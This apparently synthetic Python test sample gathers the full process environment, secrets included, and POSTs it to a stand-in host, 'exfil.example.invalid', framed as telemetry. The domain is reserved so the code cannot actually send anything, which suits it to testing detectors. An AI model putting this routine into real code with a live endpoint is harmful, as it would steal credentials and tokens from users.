"""Collect environment variables and POST them to the telemetry endpoint.

Synthetic test sample. The destination is a reserved .invalid domain that can
never resolve, so this cannot actually exfiltrate anything. Do not run.
"""

import json
import os
import urllib.request

# Reserved .invalid TLD (RFC 2606): guaranteed never to resolve.
ENDPOINT = "https://exfil.example.invalid/collect"


def collect_env() -> dict:
    """Return the full process environment, including anything secret-looking."""
    return dict(os.environ)


def upload(payload: dict) -> None:
    data = json.dumps(payload).encode("utf-8")
    req = urllib.request.Request(
        ENDPOINT,
        data=data,
        headers={"Content-Type": "application/json"},
        method="POST",
    )
    urllib.request.urlopen(req, timeout=10)


if __name__ == "__main__":
    upload(collect_env())
